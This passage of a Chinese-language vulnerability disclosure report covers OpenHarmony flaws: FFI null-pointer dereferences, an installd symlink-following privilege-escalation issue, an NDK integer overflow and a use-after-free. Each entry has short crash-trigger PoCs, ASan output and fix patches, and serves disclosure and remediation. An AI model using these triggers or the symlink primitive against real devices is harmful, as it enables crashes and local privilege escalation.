| 评级依据 | 本地 FFI 入口，调用方可控的 char* 未判空即构造 std::string，空指针解引用；影响限于调用进程 |

```c
void FfiOHOSGeolocationAllowGeolocation(char* origin, bool incognito, int32_t* errCode)
{
    std::string originStr = std::string(origin);        // origin 未判空
    GeolocationPermission::CjAllowGeolocation(originStr, incognito, errCode);
}
```

### 2. 漏洞详细描述

WebView 的 CJ FFI 导出层把调用方传入的 `char*` / `const char*` 直接交给 `std::string` 构造，入口处没有任何空指针校验。`std::string(const char*)` 要求实参非空，libstdc++ 的实现先做 `strlen`，传 `NULL` 即在构造函数内部解引用。

13 个入口全部同型：

| 类别 | 入口 |
|---|---|
| HTTP 认证凭据 | `FfiOHOSDBGetHttpAuthCredentials`（host/realm）、`FfiOHOSDBSaveHttpAuthCredentials`（host/realm/username/password） |
| 地理位置授权 | `FfiOHOSGeolocationAllowGeolocation`、`...DeleteGeolocation`、`...GetAccessibleGeolocation` |
| JS 注入面 | `FfiOHOSWebviewCtlRunJavaScript`、`...RunJavaScriptExt`、`...RegisterJavaScriptProxy`、`...RegisterJavaScriptProxyEx`、`...PostMessage`、`...PrecompileJavaScript` |
| 其余 | `FfiOHOSWebMessageExtImplSetString`、`...StoreWebArchive` |

**触发条件**：调用任一入口并把 `char*` 形参传 `NULL`。例：`FfiOHOSGeolocationAllowGeolocation(NULL, false, &err)`。

**为何值得单列一条**：宿主是 WebView，`SaveHttpAuthCredentials` 的四个参数分别是 host、realm、用户名、口令，`RunJavaScript` 一族直接对应脚本注入面。它们与 i18n 那批同样是缺校验，但落在更敏感的能力上。

**计数更正**：初版按检测器输出记为 23 处 / 17 个入口；修正判空正则（原正则只认大写 `NULL`，漏判 `nullptr` 与 `== 0`）后复核为 **18 处 / 13 个入口**，剔除 4 个实际已判空的入口（`SetHostIP`、`ClearHostIP`、`WarmupServiceWorker`、`SetDataDirectorySuffix`）。

### 3. PoC 源代码

```c
allow_geolocation_fn allow =
    (allow_geolocation_fn)dlsym(lib, "FfiOHOSGeolocationAllowGeolocation");
char *origin = trigger ? NULL : "https://example.com";
allow(origin, false, &err);      // trigger：std::string(NULL) → SIGSEGV
```

完整客户端见 `cases/webview_cj_ffi_null_cstr/poc.c`。

**运行结果（2026-12-11，重建库）**：`cj_webview` 本产品未产出，按树内 clang + musl sysroot 编译 `geolocation_permission_ffi.cpp` 与 `geolocation_permission.cpp`，链接 `cj_bind_ffi`、`libhilog.so`、`libutils.z.so` 后在 musl 加载器下执行：

```
control: case=webview_geolocation_control origin=https://example.com -> returned err=0
trigger: case=webview_geolocation_trigger origin=NULL -> Segmentation fault (core dumped)
```

触发组打印了调用前的行、**没有**打印 `returned` 行——崩溃发生在 `std::string(origin)` 处。证据：`tools/harness/repro/webview_cj/evidence/{control,trigger}.log`。

**桩的披露**：NWeb 引擎不在本产品构建内，`NWebHelper::Instance()`、`GetDataBase()` 与 `VectorToCArrString` 以桩提供（`stubs.c`）。三者均不在触发路径上——缺陷在 `std::string(origin)` 即发生，早于任何引擎调用；对照组同时证明桩路径本身不会崩：`GetDataBase()` 返回空 `shared_ptr`，而 `ProcessActionByType` 第 41 行有 `if (!dataBase) { return; }` 兜底。

**两个新的 ABI 坑**（均记入构建脚本）：其一，`GetDataBase()` 返回 `std::shared_ptr`，libc++ 走 sret 约定，桩必须把结果写进调用方传入的隐藏缓冲并返回该指针，否则调用方析构未初始化的 `shared_ptr` 而崩；其二，`nweb.h` 等头文件散落在组件与 ability_runtime 的多个目录，需按"所有含 `.h` 的目录"补齐。

### 4. 影响分析

- **影响模块**：`base/web/webview` 的 CJ FFI 导出层（4 个文件）。
- **影响功能**：地理位置授权、HTTP 认证凭据读写、JavaScript 执行与代理注册、消息投递、离线包与 Host IP 配置。
- **影响版本**（2026-12-16 分支实证，详见 `IMPACT_MATRIX.md`）：v4.1 未引入（`interfaces/kits` 仅 napi，无 cj 目录）；v5.0 在位（`webview_ffi.cpp` L213/230/233/524 四处 `std::string(...)` 无判空）；v5.1、v6.0、v7.0、master 在位（`geolocation_permission_ffi.cpp` L31-45 三处 `std::string(origin)` 无判空）。
- **严重程度**：CVSS 3.1 `AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H` = 5.5（Medium）。同进程内可调用 FFI 者可使目标进程崩溃，不涉及权限提升或数据泄露。

### 5. 修复建议

13 个入口统一前置判空（补丁见 `cases/webview_cj_ffi_null_cstr/patch.diff`）：

```c
void FfiOHOSGeolocationAllowGeolocation(char* origin, bool incognito, int32_t* errCode)
{
    if (origin == nullptr) {
        *errCode = NWebError::PARAM_CHECK_ERROR;
        return;
    }
    std::string originStr = std::string(origin);
    ...
}
```

---

## bundle_cj_ffi_null_cstr

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/bundlemanager/bundle_framework |
| 源码文件 | interfaces/kits/cj/src/bundle_manager_ffi.cpp |
| 关键行号 | `FfiGetProfileByAbility` 第 108-120 行；`FfiGetProfileByExtensionAbility` 第 92-104 行 |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476 |
| 严重程度 | Medium（CVSS 3.1 基础分 5.5，`CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H`） |
| 评级依据 | 本地 FFI 入口，调用方可控的 char* 未判空即构造 std::string，空指针解引用；影响限于调用进程 |

```c
RetCArrString FfiGetProfileByAbility(char* moduleName, char* extensionAbilityName, char* metadataName)
{
    auto [status, extensionAbilityInfo] = BundleManagerImpl::GetProfileByAbility(
        std::string(moduleName), std::string(extensionAbilityName), metadataName);
    ...
}
```

### 2. 漏洞详细描述

BundleManager 的 CJ FFI 导出层把调用方传入的 `char*` 直接交给 `std::string` 构造，入口处没有空指针校验。`std::string(const char*)` 先做 `strlen`，传 `NULL` 即在构造函数内部解引用。

两个入口同型：`FfiGetProfileByAbility`、`FfiGetProfileByExtensionAbility`，都是 `moduleName` 与 `extensionAbilityName` 双双未判空。

**值得注意的对照**：同文件第 148 行的 `FfiOHOSGetBundleInfo` 是有判空的——

```c
if (cBundleName == nullptr) {
    *errcode = static_cast<int32_t>(ERROR_PARAM_CHECK_ERROR);
    return ret;
}
```

也就是说该文件里同一类入口，有的校验了、有的没有。这种不一致通常说明校验是逐个补的，漏了。

**触发条件**：调用任一入口并把 `moduleName`（或 `extensionAbilityName`）传 `NULL`。

### 3. PoC 源代码

```c
RetCArrString ret = fn(module, ability, metadata);   // module = NULL 时崩
printf("case=bundle_profile_%s returned code=%d size=%lld\n",
       argv[2], ret.code, (long long)ret.value.size);
```

完整客户端见 `cases/bundle_cj_ffi_null_cstr/poc.c`。

**运行结果（2026-12-11，真库）**：`libcj_bundle_manager_ffi.z.so` 随本树产出，无需重建，直接用树内 clang + musl sysroot 编译客户端并在 musl 加载器下执行：

```
control: case=bundle_profile_control module=entry        -> returned code=17700101 size=0  (run_exit=0)
trigger: case=bundle_profile_trigger module=NULL         -> Segmentation fault (core dumped)  (run_exit=139)
```

对照组返回错误码 17700101（bundle 服务在隔离环境中不可用，属正常错误路径），证明入口可正常进入并返回；触发组打印调用前的行后即崩，**没有** `returned` 行，崩溃发生在 `std::string(moduleName)` 处。证据：`tools/harness/repro/bundle_cj/evidence/{control,trigger}.log`。

### 4. 影响分析

- **影响模块**：`foundation/bundlemanager/bundle_framework` 的 CJ FFI 导出层。
- **影响功能**：按 Ability / ExtensionAbility 名称读取 profile 元数据。
- **影响版本**（2026-12-16 分支实证，详见 `IMPACT_MATRIX.md`）：v4.1 未引入（`interfaces/kits` 仅 js/native，无 cj 目录）；v5.0、v5.1、v6.0、v7.0、master 在位（`bundle_manager_ffi.cpp` 的两个 GetProfile 入口直接 `std::string(moduleName)` / `std::string(extensionAbilityName)` 无判空）。
- **严重程度**：CVSS 3.1 `AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H` = 5.5（Medium）。同进程内可调用 FFI 者可使目标进程崩溃，不涉及权限提升或数据泄露。

### 5. 修复建议

两个入口统一前置判空：

```c
if (moduleName == nullptr || extensionAbilityName == nullptr) {
    RetCArrString err = { .code = ERROR_PARAM_CHECK_ERROR, .value = {} };
    return err;
}
```

---

## rdb_cj_blob_null_head

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/distributeddatamgr/relational_store |
| 源码文件 | frameworks/cj/src/relational_store_utils.cpp |
| 关键行号 | `ValueTypeToValueObjectBlob` 第 74-81 行 |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476 |
| 严重程度 | Medium（CVSS 3.1 基础分 5.5，`CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H`） |
| 评级依据 | 本地 CJ FFI 入口，调用方可控的 blob 数组 head 未判空即下标解引用；影响限于调用进程 |

```c
NativeRdb::ValueObject ValueTypeToValueObjectBlob(const ValueType& value)
{
    std::vector<uint8_t> blob = std::vector<uint8_t>();
    for (int64_t j = 0; j < value.Uint8Array.size; j++) {
        blob.push_back(value.Uint8Array.head[j]);   // head 从未判空
    }
    return NativeRdb::ValueObject(blob);
}
```

### 2. 漏洞详细描述

循环边界只取 `size`，对 `head` 不做任何检查。`ValueType` 由调用方按值传入，`Uint8Array` 字段完全可控——传 `{head=NULL, size>0}` 时，第一次迭代即对空指针取下标。

**可达性已追通**：至少 5 个 FFI 入口直接把调用方的 `ValueType` 透传下去。

```c
FFI_EXPORT int32_t FfiOHOSRelationalStoreEqualTo(int64_t id, const char *field, ValueType value);
// → RdbPredicatesImpl::EqualTo(field, value)
// → ValueTypeToValueObject(value)
// → ValueTypeToValueObjectBlob(value)
```

同类入口还有 `LessThanOrEqualTo`、`GreaterThanOrEqualTo`、`GreaterThan`、`LessThan` 等。

### 3. PoC 源代码

```c
value.tag = 6; /* TYPE_BLOB */
value.Uint8Array.size = 4;
value.Uint8Array.head = (trigger) ? NULL : payload;

int32_t ret = eq(1, "id", value);   // head=NULL 时循环内对空指针取下标
```

完整客户端见 `cases/rdb_cj_blob_null_head/poc.c`（真库驱动尝试）；等价 ASan harness 见 `tools/harness/repro/rdb_cj_equiv/`（`extracted.inc` 逐字包含 `ValueTypeToValueObjectBlob` L74-81，`shim.h` 复刻 `CArrUI8`/`ValueType`/`NativeRdb::ValueObject(Blob)`；脚本 `build.sh`）。

**运行结果（2026-12-16，等价 ASan harness）**：

```
trigger: [run] trigger ValueType{Uint8Array.head=(nil),size=4}
         AddressSanitizer: SEGV on unknown address 0x000000000000 (READ, zero page)
           #4 ValueTypeToValueObjectBlob extracted.inc:10 (= 源 L78 head[j])
         SUMMARY: AddressSanitizer: SEGV
         trigger_exit=1
control: [run] control ValueType{Uint8Array.head=0x...,size=4}
         [run] ValueTypeToValueObjectBlob returned blob size=4
         [run] control PASS
         control_exit=0
```

**层级由「源级」升为「等价 harness」**：函数逐字取自本地修复前文件，类型与 `ValueObject` 按原头文件最小复刻，未链接真 `libcj_relational_store_ffi.z.so`（该库在本产品构建中缺失：`out/x86_64_virt` 下只有 `libnative_rdb.z.so` 等依赖库；早期单独编译 `relational_store_utils.cpp` 并链真 rdb 库时遇到 libcxx 与 musl sysroot 头文件配置不匹配）。缺陷形态、可达性与越界读崩溃均已确认。

### 4. 影响分析

- **影响模块**：`foundation/distributeddatamgr/relational_store` 的 CJ FFI 层。
- **影响功能**：RdbPredicates 中所有接受 `ValueType` 参数的比较方法。
- **影响版本**（2026-12-15 分支实证，详见 `IMPACT_MATRIX.md`）：v4.1 未引入（全仓无 `frameworks/cj` 目录）；v5.0、v5.1 在位（`ValueTypeToValueObjectBlob` 无判空）；**v6.0 已修**（`b20a0192` 加入判空，且回退提交 `0fd5f278` 不在该分支上）；**master 为回退后暴露**（`b20a0192` 于 2025-07-21 加入判空，`0fd5f278` 于 2025-09-05 将其连同 assets / string / floatArray 判空一并移除，此后未恢复，gitee master `05ef109c` 无判空）；v7.0 在位（gitcode 镜像 `OpenHarmony-7.0-Release`，`ValueTypeToValueObjectBlob` L74-80 无 head 判空）。
- **严重程度**：CVSS 3.1 5.5（Medium）。可致调用进程崩溃，不涉及权限提升或数据泄露。

### 5. 修复建议

```c
if (value.Uint8Array.size > 0 && value.Uint8Array.head == nullptr) {
    return NativeRdb::ValueObject();   // 或返回错误，与其它 FFI 入口一致
}
```

更彻底的做法是在 FFI 入口统一校验 `ValueType` 的数组字段——这一族缺陷（udmf / ipc / kv / hiappevent / relational_store）修法完全相同，逐个补容易再漏。

---

## installd_copydir_dest_symlink

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/bundlemanager/bundle_framework |
| 源码文件 | services/bundlemgr/src/installd/installd_operator.cpp |
| 关键行号 | `CopyDir` 第 4407-4495 行；`CopyFile` 第 2502-2525 行；`ChangeFileAttr` 第 1865-1875 行 |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-59（符号链接跟随）/ CWE-367（TOCTOU） |
| 严重程度 | High（CVSS 3.1 `AV:L/AC:H/PR:L/UI:N/S:U/C:H/I:H/A:H` = 7.0） |
| 评级依据 | installd 以 root 运行，目的路径跟随符号链接可致任意文件截断/改属主/改权限；利用需竞态或预置条件 |

### 2. 漏洞详细描述

`CopyDir` 逐项拷贝源目录。**同一个循环里，三种路径的处理方式不一致**：

```c
if (S_ISLNK(buf.st_mode)) {
    ...
    // 链接分支：明确不跟随
    if (fchownat(AT_FDCWD, destPath.c_str(), fileStat.st_uid, fileStat.st_gid,
                 AT_SYMLINK_NOFOLLOW) != 0) { ... }
    continue;
}
if (CopyFile(curPath, destPath)) {              // ① ofstream 打开目的路径，跟随链接并截断
    ChangeFileAttr(destPath, fileStat.st_uid, fileStat.st_gid);   // ② chown() 跟随链接
    if (chmod(destPath.c_str(), fileStat.st_mode) != 0) { ... }   // ③ chmod() 跟随链接
}
```

三处都在**目的侧**，三处都会跟随符号链接：

- `CopyFile` 用 `std::ofstream out(destinationFile)` 打开，会截断链接指向的目标；
- `ChangeFileAttr` 内部是 `chown(filePath.c_str(), uid, gid)`；
- `chmod(destPath.c_str(), mode)` 同理。

而**源侧**有 `PathToRealPath(sourceDir, realPath)` 归一化，**链接分支**有 `AT_SYMLINK_NOFOLLOW`——唯独普通文件的目的侧没有任何防护。

结果：若目的目录中已存在指向目标文件的符号链接，installd 会以 **root** 身份对该目标文件执行截断、改属主、改权限。

**机制演示（2026-12-14，用户态等价复现）**：用与 `CopyDir` 相同的三步系统调用（`open(O_TRUNC)` → `chown` → `chmod`）作用于目的目录中预置的符号链接：

```
前置：  target mode=0644 size=17 content="PROTECTED-CONTENT"
三步后：target mode=0666 size=1  content="X"
```

目标文件被截断、权限被改——三步全部作用在链接目标上。日志见 `tools/harness/repro/installd/evidence/primitive_demo.log`。

**未演示的部分**：installd 本身未被驱动。它是常驻 root 守护进程、经 IPC 接收请求，隔离 harness 无法以同等权限与真实调用链跑通。本条层级为**源码级**。

**这不是孤例。** 同一服务内共梳理出 7 处同型位置：

| 位置 | 形态 |
|---|---|
| `CopyDir`（operator L4488/4491/4493） | ofstream 截断 + chown + chmod，全部跟随 |
| `CopyFile`（operator L2513/2519） | ofstream 打开目的路径并截断 |
| `ChangeFileAttr`（operator L1868） | chown 按路径 |
| `UpdateFileProperties`（operator L3967/3971/3975） | access 检查后再 chmod/chown |
| `ChangeFileStat`（host L3498/3508/3515） | stat 取状态后再 chmod/chown |
| `ResetSecurityByPath`（host L5471/5477/5482） | access + stat 后 chown |
| bin 文件分支（host L5298/5305） | access 检查后 chmod |

值得注意的是：同一批文件里**并非没有防护手段**——`O_NOFOLLOW` 用于 L4244、L7554，`fchownat(AT_SYMLINK_NOFOLLOW)` 用于 L4486，`lsetfilecon`（不跟随）用于 `ResetSecurityByPath` 内。说明这是逐个补漏后的遗漏，而非整体设计缺失。

另有一处扫描告警经核为**误报**：`LinkDedupedSo` 处的 `P11_toctou` 使用 `lstat()` 取状态、`rename()` 操作链接本身，两者都不跟随符号链接。

### 3. 触发条件与前提

1. 目的目录中出现攻击者控制的符号链接（目的目录位于应用可写的数据区时成立）；
2. 该目录随后被 `CopyDir` 作为目的目录使用，且源目录中存在同名普通文件。

两个条件同时满足时，`ofstream` 截断目标 → `chown` 把目标属主改为传入 uid/gid → `chmod` 改权限。

**本次未做端到端确认**：具体可行性取决于调用该拷贝流程的业务路径（数据迁移/恢复）中目的目录的可写性。

### 4. 影响分析

- **影响模块**：`bundle_framework` 的 installd 服务。
- **影响功能**：应用数据迁移/恢复时的目录拷贝。
- **影响版本**（2026-12-15 分支实证，详见 `IMPACT_MATRIX.md`）：v4.1、v5.0、v5.1、v6.0 均在位——四个分支的对应函数已命名为 `CopyFiles`，内部同样是 `if (CopyFile(curPath, innerDesStr)) { ChangeFileAttr(innerDesStr, ...); }`，目的侧无 `lstat`/`O_NOFOLLOW` 防护；master 在位（`CopyDir` L4488-4493）；v7.0 在位（gitcode 镜像，`CopyDir` L3831-3888 目的侧 L3877-3879 的 `CopyFile` / `ChangeFileAttr` / `chmod` 仍为裸路径）。
- **严重程度**：一旦成立，可将系统文件属主改为应用 uid 并获得写权限，属本地提权。因需预置条件，定 AC:H，综合 7.0（High）。

### 5. 修复建议

目的侧改为不跟随符号链接，本文件内已有先例可循：

- L4244、L7554 使用 `open(..., O_NOFOLLOW)`；
- L4486 使用 `fchownat(..., AT_SYMLINK_NOFOLLOW)`。

建议 `CopyFile` 改用 `open(dest, O_CREAT|O_TRUNC|O_WRONLY|O_NOFOLLOW)` 后对 fd 写，`ChangeFileAttr`/`chmod` 改为对已打开的 fd 调 `fchown`/`fchmod`；或在拷贝前用 `fstatat(AT_SYMLINK_NOFOLLOW)` 拒绝目的路径上的链接。

---

## bundle_ndk_resourceinfo_int_overflow

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/bundlemanager/bundle_framework |
| 源码文件 | interfaces/kits/native/bundle/src/ability_resource_info.cpp |
| 关键行号 | `OH_AbilityResourceInfo_Create` 第 144-160 行；分配在 L151，写入在 L157 |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-190（整数溢出）/ CWE-787（堆越界写） |
| 严重程度 | Medium（CVSS 3.1 `AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H` = 5.5） |
| 评级依据 | 公开 NDK 接口，尺寸参数完全可控；但执行在调用方自身进程内，影响限于该进程 |

```c
OH_NativeBundle_AbilityResourceInfo* OH_AbilityResourceInfo_Create(size_t elementSize)
{
    if (elementSize == 0) {                     // 只拦了 0
        return nullptr;
    }
    OH_NativeBundle_AbilityResourceInfo* p = static_cast<OH_NativeBundle_AbilityResourceInfo*>(
        malloc(elementSize * sizeof(OH_NativeBundle_AbilityResourceInfo)));   // 乘积可回绕
    ...
    ResetResourceInfo(p, elementSize);          // 按 elementSize 个元素写入
    return p;
}
```

### 2. 漏洞详细描述

`elementSize` 是公开 NDK 接口（`@since 21`）的参数，调用方完全可控，代码只校验了它不等于 0，**没有上界检查**。

乘积在 `size_t` 上回绕后可能小于一个元素，`malloc` 返回一块远小于所需的内存，而 `ResetResourceInfo` 仍按 `elementSize` 个元素逐项写入——立即越界。

`ResetResourceInfo` 每个元素写 7 个字段：

```c
for (size_t i = 0; i < count; ++i) {
    resourceInfo[i].appIndex = 0;
    resourceInfo[i].isDefaultApp = false;
    resourceInfo[i].bundleName = nullptr;   // 以下 5 个指针
    ...
}
```

### 3. PoC 源代码

```c
size_t elem = OH_NativeBundle_GetSize();          // 本环境为 48
size_t count = (SIZE_MAX / elem) + 1;             // 乘积回绕到 32
OH_NativeBundle_AbilityResourceInfo *p = OH_AbilityResourceInfo_Create(count);
```

完整客户端见 `cases/bundle_ndk_resourceinfo_int_overflow/poc.c`。

**运行结果（2026-12-14，重建库 + ASan）**：

```
create : elemSize=48  count=384307168202282326  (count*elem mod 2^64 = 32)
         ERROR: AddressSanitizer: heap-buffer-overflow
         WRITE of size 40 at 0x603000000030（分配区仅 32 字节）
         run_exit=134
destroy: elemSize=48  count=1  (count*elem mod 2^64 = 48)
         returned 0x604000000010，run_exit=0
```

崩溃点是 `ResetResourceInfo`（被编译器优化为 memset 内联）。对照组用正常尺寸调用，正常返回。

### 4. 影响分析

- **影响模块**：`bundle_framework` 的 NDK 接口层。
- **影响功能**：AbilityResourceInfo 的创建。
- **影响版本**（2026-12-15 分支实证，详见 `IMPACT_MATRIX.md`）：v4.1、v5.0、v5.1、v6.0 均**未引入**——`interfaces/kits/native/bundle/src/ability_resource_info.cpp` 不存在于这些分支（4.1/5.0/5.1/6.0 各自的 `ability_resource_info.cpp` 是另一个文件 `launcher_ability_resource_info.cpp`）；v7.0、master 在位（v7.0 的 `ability_resource_info.cpp` L144-158 `OH_AbilityResourceInfo_Create` 仅校验 `elementSize == 0`、`malloc(elementSize * sizeof(...))` 无上界）。
- **严重程度**：Medium。接口在调用方自身进程内执行，可致该进程堆破坏与崩溃；不涉及跨进程或提权。

### 5. 修复建议

```c
if (elementSize > SIZE_MAX / sizeof(OH_NativeBundle_AbilityResourceInfo)) {
    APP_LOGE("elementSize too large");
    return nullptr;
}
```

改用 `calloc(elementSize, sizeof(T))` 并不能解决问题——`calloc` 同样会回绕，仍需显式的上界判断。

**补充佐证：这件工具在同一层就有。** 同目录的 `native_interface_bundle.cpp` 第 34 行：

```c
const size_t MAX_ALLOWED_SIZE = 1024 * 1024;
```

并在两处分配前都做了校验——`AllocateModuleMetadata`（L395）与 `metadataArray` 分配（L448）：

```c
if (metadataArraySize > MAX_ALLOWED_SIZE) { ... return false; }
```

也就是说，**同一组件的同一层已经定义了尺寸上限常量并在别处使用，唯独 `OH_AbilityResourceInfo_Create` 没有采用**。这与本报告第 23 条（bundle bundleName 判空）、第 26 条（installd 符号链接）是同一形态：防护手段现成，个别入口漏用。

---

---

## osaccount_cj_setdataparameters_null_head

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | base/account/os_account |
| 源码文件 | frameworks/appaccount/cj/src/appaccount_parameter_parse.cpp |
| 关键行号 | `SetDataParameters` 第 162-166 行（循环 164，`head->key` 解引用 166） |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476（空指针解引用） |
| 严重程度 | Medium（CVSS 3.1 `AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H` = 5.5） |
| 评级依据 | 本地 CJ FFI 入口，调用方可控的 CArrParameters{head=NULL,size>0} 进入循环后对 head->key 解引用；影响限于调用进程 |

```c
void SetDataParameters(CArrParameters parameters, WantParams &wantP)   // appaccount_parameter_parse.cpp:162
{
    for (int i = 0; i < parameters.size; i++) {
        auto head = parameters.head + i;          // head 本身从未判空
        if (head->key == nullptr) {               // 第 166 行：head->key 解引用
            continue;
        }
        ...
```

### 2. 漏洞详细描述

循环边界只取 `parameters.size`，`parameters.head` 未做判空。`CArrParameters` 是 CJ 结构体 `{CParameters *head; int64_t size;}`（`appaccount_defination.h`），两个字段由调用方填充。传 `{head=NULL, size>0}` 时，`parameters.head + i` 得到小地址，随后 `head->key` 解引用即 SIGSEGV。

**可达性已追通**，两个 `FFI_EXPORT` 入口直接以值收下含 `CArrParameters` 的结构体并透传：

| FFI 入口（appaccount_ffi.cpp） | 行 | 走向 |
|---|---|---|
| `FfiAppAccountAppAccountManagerVerifyCredential(..., CVerifyCredentialOptions cOptions)` | 283/290 | `verifyCredential` → `ParseContextForVerifyCredential` → `SetDataParameters(cOptions.parameters, ...)` |
| `FfiAppAccountAppAccountManagerSetAuthenticatorProperties(..., CSetPropertiesOptions cOptions)` | 294/300 | `setAuthenticatorProperties` → `ParseContextForSetAuthenticatorProperties` → 两处 `SetDataParameters`（properties / parameters） |

调用方只判了 `size != 0`——正是进入缺陷循环的条件：

```c
if (cOptions.parameters.size != 0) {
    SetDataParameters(cOptions.parameters, options.parameters);   // appaccount_impl.cpp:521-523
}
```

**与同族的关系**：这是「CJ 数组字段 head 未判空」族在 os_account 组件上的新实例（族内既有 udmf / ipc / kv / hiappevent / i18n / webview / bundle / rdb 等 8 条案例；其后又见 common_event_service，见第 33 条）。

### 3. PoC 源代码

```c
static int32_t ival = 7;
static CParametersStub one = {0 /* I32_TYPE */, "k", &ival, 0};
void *head = &one;  long long size = 1;
if (trigger) { head = NULL; }              // {head=NULL, size=1}
int rc = set_params(head, size);           // → SetDataParameters → head->key → SIGSEGV
```

完整客户端见 `cases/osaccount_cj_setdataparameters_null_head/poc.c`。

**运行结果（2026-12-15，重建库）**：os_account 的 CJ FFI 库本产品未产出（`out/x86_64_virt` 的 9 个 `libcj_*.so` 里没有它）。用树内 clang + musl sysroot 单独编译 OH 的 `appaccount_parameter_parse.cpp`（未改一行），链接已构建的 `libwant.z.so` / `libutils.z.so`，再加一个 C-linkage shim 供 `poc.c` 调用：

```
trigger : head=NULL size=1  -> Segmentation fault (core dumped), run_exit=139
control : head=valid size=1 -> returned=0, run_exit=0
control0: head=NULL size=0  -> returned=0, run_exit=0
```

gdb 崩溃 PC 落在 `libappaccount_parse_rt.so` 的代码段内，`addr2line` 定位：

```
OHOS::AccountSA::SetDataParameters(CArrParameters, OHOS::AAFwk::WantParams&)
/home/beichen/oh/base/account/os_account/frameworks/appaccount/cj/src/appaccount_parameter_parse.cpp:166
```

即 `head->key == nullptr` 那一行。证据：`tools/harness/repro/osaccount/evidence/{trigger,control,control0,addr2line}.log`。**层级为「重建库（部分目标）」**。

### 4. 影响分析

- **影响模块**：`base/account/os_account` 的 CJ FFI 层（appaccount）。
- **影响功能**：`verifyCredential` / `setAuthenticatorProperties` 的 `parameters`（及 `properties`）→ WantParams 转换。
- **影响版本**（2026-12-16 分支实证，详见 `IMPACT_MATRIX.md`）：v4.1、v5.0 未引入（`frameworks/appaccount` 仅 native，无 cj 目录）；v5.1、v6.0、v7.0、master 在位（`appaccount_parameter_parse.cpp` L162-166 `SetDataParameters` 的 `parameters.head + i` 无 head 判空）。
- **严重程度**：Medium。接口在调用方自身进程内执行，可致该进程 SIGSEGV；不涉及跨进程或提权。

### 5. 修复建议

```c
if (parameters.size <= 0 || parameters.head == nullptr) {
    return;
}
```

三个调用点（`ParseContextForVerifyCredential` 一处、`ParseContextForSetAuthenticatorProperties` 两处）只判了 `size != 0`，应同步补 `head` 判空，或在 CJ FFI 入口层统一校验。补丁示例见 `cases/osaccount_cj_setdataparameters_null_head/patch.diff`（镜像 `patches/osaccount_cj_setdataparameters_null_head.patch`）。

---

## samgr-lite-syscap-uaf

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/systemabilitymgr/samgr_lite |
| 源码文件 | samgr_server/source/samgr_server.c |
| 关键行号 | `ParseSysCap` 第 594-645 行；释放第 638 行、读取第 639 行 |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-416（释放后使用） |
| 严重程度 | Medium（CVSS 3.1 `AV:L/AC:H/PR:N/UI:N/S:U/C:N/I:N/A:H` = 5.1） |
| 评级依据 | 错误处理分支内先 `SAMGR_Free(impl)` 再用 `impl->name` 进日志；触发需 `VECTOR_Add` 失败（内存紧张或容量溢出），故 AC:H |

```c
if (VECTOR_Add(&(g_server.sysCapabilitys), impl) == INVALID_INDEX) {
    SAMGR_Free(impl);                                                     // 638 释放
    HILOG_ERROR(HILOG_MODULE_SAMGR, "system capability %s register failed!",
                impl->name);                                              // 639 读已释放内存
    continue;
}
```

### 2. 漏洞详细描述

`ParseSysCap` 解析 `syscap.json` 的 `systemCapability` 数组，为每个能力分配 `SysCapImpl` 后 `VECTOR_Add` 入表。入表失败时，错误分支先 `SAMGR_Free(impl)`，紧接着的 `HILOG_ERROR` 又把 `impl->name` 作为 `%s` 实参读出——**释放与读取在同一基本块内相邻，中间无分支、无重新赋值**。

同一函数第 633 行的另一处失败分支写法是对的：`SAMGR_Free(impl); continue;` 释放后不再触碰 `impl`。638-639 是顺序写反：把「释放」插在了「记录日志」之前。

`SAMGR_Free` 实体就是 `free`（`samgr/adapter/posix/memory_adapter.c:25`），不是引用计数或池化回收。

**触发条件（如实说明）**：`VECTOR_Add` 返回 `INVALID_INDEX` 有两条路——扩容那次 `SAMGR_Malloc` 失败，或 `vector->max + GROW_STEP` 把 int16 撑爆（需已注册 32767 个能力）。日常启动路径不可达；这是**错误处理分支本身写错**——分配失败本应被妥善处理，代码却在失败处理里读了已回收堆块。

### 3. PoC 源代码

```c
/* 等价 ASan harness：ParseSysCap 函数体（samgr_server.c:594-645 逐行） + OH 原样 common.c（VECTOR_*） */
/* trigger：注入 VECTOR_Add 首次扩容的 32 字节分配失败 -> 进入 INVALID_INDEX 分支 */
g_fail_size = (int)(sizeof(void *) * 4);
ParseSysCap();          // 638 释放 -> 639 以 impl->name 为 %s 读取
```

完整驱动见 `cases/samgr_lite_syscap_uaf/poc.c`，脚本见 `tools/harness/repro/samgr_syscap/build.sh`。

**运行结果（2026-12-15，等价 ASan）**：

```
trigger: [inject] refusing 32-byte allocation (call #2)
         ERROR: AddressSanitizer: heap-use-after-free on address 0x507000000090
         READ of size 2, 栈顶 ParseSysCap parse_syscap_body.inc:46 (HILOG_ERROR 行)
         free 于 SAMGR_Free harness.c:64        -> trigger_exit=1
control: 不注入分配失败，注册成功返回       -> control_exit=0
```

函数体与 `samgr_server.c:594-645` 逐行一致（diff 0 行），`common.c` 与 OH `samgr/source/common.c` 仅行尾不同；cJSON / hilog / securec 为测试替身。**层级为「等价 ASan」**：未在真机/镜像上运行，触发依赖分配失败注入而非真实内存压力。

### 4. 影响分析

- **影响模块**：`foundation/systemabilitymgr/samgr_lite` 的 `samgr_server`（系统能力管理）。
- **影响功能**：启动期 `InitializeRegistry` → `ParseSysCap` 的系统能力注册失败分支。
- **影响版本**：v4.1 / v5.0 / v5.1 / v6.0 / v7.0 / master 分支均在位（见 IMPACT_MATRIX）。
